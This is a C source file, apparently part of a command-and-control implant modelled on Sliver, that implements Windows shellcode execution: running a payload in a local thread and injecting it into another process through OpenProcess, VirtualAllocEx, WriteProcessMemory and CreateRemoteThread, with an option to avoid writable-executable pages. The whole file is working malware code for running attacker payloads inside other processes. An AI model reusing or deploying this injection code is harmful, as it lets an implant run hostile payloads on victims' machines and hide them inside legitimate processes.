/* src/platform/win32/inject.c - TaskReq: write shellcode into another process and run it. */
#if !defined(_WIN32)
#error "src/platform/win32/inject.c must only be compiled for win32 targets"
#endif

#include "sliver/inject.h"

#include "sliver/log.h"

#include <windows.h>

static unsigned long g_inject_error = 0;
static const char *g_inject_step = "";

unsigned long sliver_inject_last_error(void) { return g_inject_error; }
const char *sliver_inject_last_step(void) { return g_inject_step; }

int sliver_local_shellcode(const unsigned char *data, size_t len, int rwx_pages) {
  void *mem = NULL;
  HANDLE thread = NULL;
  DWORD old_protect = 0;
  int rc = -1;

  if (data == NULL || len == 0) {
    return -1;
  }
  g_inject_step = "local";
  g_inject_error = 0;
  mem = VirtualAlloc(NULL, len, MEM_COMMIT | MEM_RESERVE,
                     rwx_pages ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE);
  if (mem == NULL) {
    g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "VirtualAlloc(local)";
    LOG_DEBUG("inject: local VirtualAlloc(%u) failed (%lu)", (unsigned)len, g_inject_error);
    return -1;
  }
  memcpy(mem, data, len);
  if (!rwx_pages) {
    /* Flip RW -> RX before the thread exists (the classic "no RWX" TaskReq). */
    if (!VirtualProtect(mem, len, PAGE_EXECUTE_READ, &old_protect)) {
      g_inject_error = (unsigned long)GetLastError();
      g_inject_step = "VirtualProtect(local)";
      LOG_DEBUG("inject: local VirtualProtect failed (%lu)", g_inject_error);
      (void)VirtualFree(mem, 0, MEM_RELEASE);
      return -1;
    }
  }
  thread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
  if (thread == NULL) {
    g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "CreateThread(local)";
    LOG_DEBUG("inject: CreateThread(local) failed (%lu)", g_inject_error);
    (void)VirtualFree(mem, 0, MEM_RELEASE);
    return -1;
  }
  (void)CloseHandle(thread);
  rc = 0;
  LOG_DEBUG("inject: local shellcode thread started (%u bytes, rwx=%d)", (unsigned)len, rwx_pages);
  return rc;
}

int sliver_inject_shellcode(uint32_t pid, const unsigned char *data, size_t len, int rwx_pages) {
  HANDLE process;
  void *remote = NULL;
  HANDLE thread = NULL;
  DWORD old_protect = 0;
  int rc = -1;

  if (pid == 0 || data == NULL || len == 0) {
    return -1;
  }
  process = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION |
                            PROCESS_VM_WRITE | PROCESS_VM_READ,
                        FALSE, (DWORD)pid);
  if (process == NULL) {
    g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "OpenProcess";
    LOG_DEBUG("inject: OpenProcess(%lu) failed (%lu)", (unsigned long)pid, g_inject_error);
    return -1;
  }
  g_inject_error = 0;
  g_inject_step = "";
  remote = VirtualAllocEx(process, NULL, len, MEM_COMMIT | MEM_RESERVE,
                          rwx_pages ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE);
  if (remote == NULL) {
    g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "VirtualAllocEx";
    LOG_DEBUG("inject: VirtualAllocEx failed (%lu)", g_inject_error);
    goto cleanup;
  }
  if (!WriteProcessMemory(process, remote, data, len, NULL)) {
    g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "WriteProcessMemory";
    LOG_DEBUG("inject: WriteProcessMemory failed (%lu)", g_inject_error);
    goto cleanup;
  }
  if (!rwx_pages) {
    /* Flip RW -> RX before the thread exists, so the payload is never both writable and
     * executable at the same time. */
    if (!VirtualProtectEx(process, remote, len, PAGE_EXECUTE_READ, &old_protect)) {
      g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "VirtualProtectEx";
    LOG_DEBUG("inject: VirtualProtectEx failed (%lu)", g_inject_error);
      goto cleanup;
    }
  }
  thread = CreateRemoteThread(process, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
  if (thread == NULL) {
    g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "CreateRemoteThread";
    LOG_DEBUG("inject: CreateRemoteThread failed (%lu)", g_inject_error);
    goto cleanup;
  }
  rc = 0;

cleanup:
  if (thread != NULL) {
    (void)CloseHandle(thread);
  }
  if (rc != 0 && remote != NULL) {
    (void)VirtualFreeEx(process, remote, 0, MEM_RELEASE);
  }
  (void)CloseHandle(process);
  return rc;
}
